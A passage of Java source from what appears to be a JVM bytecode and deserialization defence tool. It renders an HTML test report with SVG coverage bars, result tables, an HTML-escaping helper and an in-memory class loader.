        int wireTotal = 0;
        int wirePassed = 0;
        int bytecodeTotal = 0;
        int bytecodePassed = 0;
        for (ChaosCaseResult r : sum.attacks()) {
            if (r.category().startsWith("WIRE_")) {
                wireTotal++;
                if (r.passed()) wirePassed++;
            } else {
                bytecodeTotal++;
                if (r.passed()) bytecodePassed++;
            }
        }
        int livePatchTargets = (int) buildAttackFixtures().stream()
            .filter(AttackFixture::testLiveNeutralize)
            .count();

        StringBuilder layerSvg = new StringBuilder();
        layerSvg.append("<svg viewBox='0 0 560 205' width='100%' height='205' xmlns='http://www.w3.org/2000/svg'>");
        layerSvg.append("<rect width='560' height='205' rx='10' fill='#070c16' stroke='#1e293b'/>");
        layerSvg.append("<text x='18' y='26' fill='#94a3b8' font-family='monospace' font-size='11'>")
                .append("ByteWarden 4-Pillar JVM Containment Coverage</text>");
        Object[][] bars = {
            {"JVMS Bytecode Sinks", bytecodePassed, bytecodeTotal, "#38bdf8"},
            {"Live -Xverify:all Patch", sum.liveNeutralizedCount(), livePatchTargets, "#10b981"},
            {"0xACED Wire Firewall", wirePassed, wireTotal, "#f59e0b"},
            {"Benign 0% FP Gate", sum.benignPassed(), sum.benign().size(), "#a78bfa"}
        };
        for (int i = 0; i < bars.length; i++) {
            double y = 48.0 + i * 36.0;
            String lbl = (String) bars[i][0];
            int got = (Integer) bars[i][1];
            int tot = (Integer) bars[i][2];
            String col = (String) bars[i][3];
            double w = tot == 0 ? 0.0 : (got * 280.0 / tot);
            int pct = tot == 0 ? 0 : (int) Math.round(got * 100.0 / tot);
            layerSvg.append(String.format(Locale.ROOT,
                "<text x='18' y='%.1f' fill='#cbd5e1' font-family='monospace' font-size='11'>%s</text>",
                y + 14.0, esc(lbl)));
            layerSvg.append(String.format(Locale.ROOT,
                "<rect x='190' y='%.1f' width='%.1f' height='20' rx='4' fill='%s' fill-opacity='0.85'/>",
                y, w, col));
            layerSvg.append(String.format(Locale.ROOT,
                "<text x='%.1f' y='%.1f' fill='#e2e8f0' font-family='monospace' font-size='11'>%d / %d (%d%%)</text>",
                198.0 + w, y + 14.0, got, tot, pct));
        }
        layerSvg.append("</svg>");

        BenchPoint vt = sum.benchPoints().get(sum.benchPoints().size() - 1);
        StringBuilder out = new StringBuilder(8192);
        out.append("<!DOCTYPE html>\n<html lang='en'>\n<head>\n<meta charset='utf-8'/>\n")
           .append("<meta name='viewport' content='width=device-width,initial-scale=1'/>\n")
           .append("<title>bytewarden-java — 12-Attack JVM Bytecode &amp; Serialization Executive Report</title>\n")
           .append("<style>\n")
           .append(":root{--bg:#060a12;--panel:#0d1422;--border:#1e293b;--text:#e2e8f0;--muted:#94a3b8;--cyan:#38bdf8;--green:#10b981;--amber:#f59e0b;--red:#f43f5e;}\n")
           .append("*{box-sizing:border-box;}body{margin:0;background:var(--bg);color:var(--text);font-family:Inter,-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif;line-height:1.55;}\n")
           .append(".wrap{max-width:1180px;margin:0 auto;padding:2.4rem 1.4rem 4rem;}\n")
           .append(".eyebrow{font-family:monospace;font-size:.76rem;color:var(--cyan);letter-spacing:.08em;text-transform:uppercase;}\n")
           .append("h1{margin:.35rem 0 .5rem;font-size:1.95rem;letter-spacing:-.02em;}\n")
           .append(".sub{color:var(--muted);max-width:880px;margin-bottom:1.75rem;}\n")
           .append(".kpis{display:grid;grid-template-columns:repeat(auto-fit,minmax(185px,1fr));gap:.95rem;margin-bottom:1.7rem;}\n")
           .append(".kpi{background:var(--panel);border:1px solid var(--border);border-radius:12px;padding:1.05rem 1.15rem;}\n")
           .append(".kpi .lbl{font-family:monospace;font-size:.71rem;color:var(--muted);text-transform:uppercase;}\n")
           .append(".kpi .val{font-family:monospace;font-size:1.42rem;font-weight:700;color:var(--green);margin-top:.2rem;}\n")
           .append(".kpi .val.cyan{color:var(--cyan);}\n")
           .append(".charts{display:grid;grid-template-columns:repeat(auto-fit,minmax(460px,1fr));gap:1.1rem;margin-bottom:2rem;}\n")
           .append("h2{font-size:1.22rem;margin:2rem 0 .85rem;border-bottom:1px solid var(--border);padding-bottom:.45rem;}\n")
           .append(".tbl-wrap{width:100%;overflow-x:auto;border-radius:10px;}\n")
           .append("table{width:100%;border-collapse:collapse;background:var(--panel);border:1px solid var(--border);border-radius:10px;overflow:hidden;font-size:.82rem;}\n")
           .append("th,td{padding:.52rem .6rem;text-align:left;border-bottom:1px solid #162033;vertical-align:top;}\n")
           .append("td:first-child{white-space:nowrap;}\n")
           .append("th{font-family:monospace;font-size:.71rem;text-transform:uppercase;color:var(--muted);background:#0a101d;white-space:nowrap;}\n")
           .append(".pill{display:inline-block;font-family:monospace;font-size:.69rem;padding:.15rem .46rem;border-radius:999px;font-weight:700;white-space:nowrap;}\n")
           .append(".pill-pass{background:rgba(16,185,129,.15);color:#6ee7b7;border:1px solid rgba(16,185,129,.4);}\n")
           .append(".pill-cyan{background:rgba(56,189,248,.15);color:#7dd3fc;border:1px solid rgba(56,189,248,.4);}\n")
           .append(".pill-fail{background:rgba(244,63,94,.15);color:#fda4af;border:1px solid rgba(244,63,94,.4);}\n")
           .append("code{font-family:'JetBrains Mono',Consolas,monospace;font-size:.76rem;color:#7dd3fc;overflow-wrap:anywhere;word-break:break-word;}\n")
           .append("a{color:var(--cyan);text-decoration:none;}\n")
           .append("</style>\n</head>\n<body>\n<main class='wrap'>\n")
           .append("<div class='eyebrow'>bytewarden-java v").append(SecurityModels.VERSION)
           .append(" &bull; 100% Pure Modern Java 21/25 &bull; Zero Dependencies &bull; CLI-Generated Report</div>\n")
           .append("<h1>12-Attack JVM Bytecode, Gadget-Chain &amp; Wire Serialization Report</h1>\n")
           .append("<p class='sub'>Generated deterministically by <code>java -Xverify:all -jar bytewarden.jar chaos --report</code>. Verifies from-scratch JVMS §4 bytecode parsing, interprocedural BFS deserialization gadget-chain tracing, binary <code>BytecodePatcher</code> neutralization under strict <code>-Xverify:all</code>, and pre-instantiation <code>0xACED</code> wire firewall defense.</p>\n");

        out.append("<div class='kpis'>\n")
           .append("<div class='kpi'><div class='lbl'>JVM Attacks Defeated</div><div class='val'>")
           .append(sum.attacksDefeated()).append(" / ").append(sum.attacks().size()).append("</div></div>\n")
           .append("<div class='kpi'><div class='lbl'>Live -Xverify:all Patched</div><div class='val cyan'>")
           .append(sum.liveNeutralizedCount()).append(" / ").append(livePatchTargets).append(" Blocked</div></div>\n")
           .append("<div class='kpi'><div class='lbl'>Benign Workloads (0% FP)</div><div class='val'>")
           .append(sum.benignPassed()).append(" / ").append(sum.benign().size()).append("</div></div>\n")
           .append("<div class='kpi'><div class='lbl'>Virtual-Thread Throughput</div><div class='val cyan'>")
           .append(String.format(Locale.ROOT, "%,.0f cls/s", vt.classesPerSec())).append("</div></div>\n")
           .append("<div class='kpi'><div class='lbl'>Bytecode Scan Speed</div><div class='val cyan'>")
           .append(String.format(Locale.ROOT, "%.1f MB/s", vt.mbPerSec())).append("</div></div>\n")
           .append("<div class='kpi'><div class='lbl'>Aggregate SHA-256 Lock</div><div class='val cyan' style='font-size:1.05rem'>")
           .append(sum.aggregateClassReport().aggregateSha256().substring(0, 14)).append("…</div></div>\n")
           .append("</div>\n");

        out.append("<div class='charts'>\n").append(perfSvg).append("\n").append(layerSvg).append("\n</div>\n");

        out.append("<h2>12-Attack Live JVM Bytecode, Gadget-Chain &amp; 0xACED Wire Matrix</h2>\n")
           .append("<div class='tbl-wrap'><table><thead><tr><th>ID</th><th>Attack Vector</th><th>Category</th><th>Rule(s)</th><th>Witness / Containment</th><th>Live Patch</th><th>Status</th></tr></thead><tbody>\n");
        for (ChaosCaseResult r : sum.attacks()) {
            out.append("<tr><td><code>").append(esc(r.id())).append("</code></td>")
               .append("<td><strong>").append(esc(r.name())).append("</strong><br/><span style='color:#94a3b8;font-size:.76rem'>")
               .append(esc(r.description())).append("</span></td>")
               .append("<td><code>").append(esc(r.category())).append("</code></td>")
               .append("<td><code>").append(esc(r.triggeredRules())).append("</code></td>")
               .append("<td><code>").append(esc(r.witnessSummary())).append("</code></td>")
               .append("<td>").append(r.liveNeutralized() ? "<span class='pill pill-cyan'>PATCHED</span>" : "<span style='color:#64748b;font-family:monospace;font-size:.72rem'>STATIC/WIRE</span>").append("</td>")
               .append("<td>").append(r.passed() ? "<span class='pill pill-pass'>DEFEATED</span>" : "<span class='pill pill-fail'>MISSED</span>").append("</td></tr>\n");
        }
        out.append("</tbody></table></div>\n");

        out.append("<h2>4 Benign Compiled Enterprise Classes (Zero False-Positive Gate)</h2>\n")
           .append("<div class='tbl-wrap'><table><thead><tr><th>ID</th><th>Clean Class Workload</th><th>SHA-256</th><th>Verification</th><th>Status</th></tr></thead><tbody>\n");
        for (ChaosCaseResult r : sum.benign()) {
            out.append("<tr><td><code>").append(esc(r.id())).append("</code></td>")
               .append("<td><strong>").append(esc(r.name())).append("</strong><br/><span style='color:#94a3b8;font-size:.76rem'>")
               .append(esc(r.description())).append("</span></td>")
               .append("<td><code>").append(esc(r.sha256Short())).append("</code></td>")
               .append("<td><code>").append(esc(r.witnessSummary())).append("</code></td>")
               .append("<td>").append(r.passed() ? "<span class='pill pill-pass'>CLEAN ALLOW</span>" : "<span class='pill pill-fail'>FALSE POS</span>").append("</td></tr>\n");
        }
        out.append("</tbody></table></div>\n");

        out.append("<p style='margin-top:2rem;color:#94a3b8;font-size:.84rem;'>")
           .append("<a href='./index.html'>&larr; Project Home</a> &bull; ")
           .append("<a href='./lab.html'>Launch Interactive ByteWarden JVM Lab &rarr;</a> &bull; ")
           .append("<a href='https://github.com/jdishongh3/bytewarden-java'>GitHub: jdishongh3/bytewarden-java</a></p>\n")
           .append("</main>\n</body>\n</html>\n");
        return out.toString();
    }

    private static String esc(String s) {
        StringBuilder sb = new StringBuilder(s.length() + 16);
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            switch (c) {
                case '&' -> sb.append("&amp;");
                case '<' -> sb.append("&lt;");
                case '>' -> sb.append("&gt;");
                case '"' -> sb.append("&quot;");
                case '\'' -> sb.append("&#39;");
                default -> sb.append(c);
            }
        }
        return sb.toString();
    }

    public static final class InMemoryClassLoader extends ClassLoader {
        private final String targetName;
        private final byte[] bytes;

        public InMemoryClassLoader(String targetDotName, byte[] bytes) {
            super(ChaosSuite.class.getClassLoader());
            this.targetName = targetDotName;
            this.bytes = bytes;
        }

        @Override
        protected Class<?> findClass(String name) throws ClassNotFoundException {
            if (targetName.equals(name)) {
                return defineClass(name, bytes, 0, bytes.length);
            }
            return super.findClass(name);
        }
    }
}
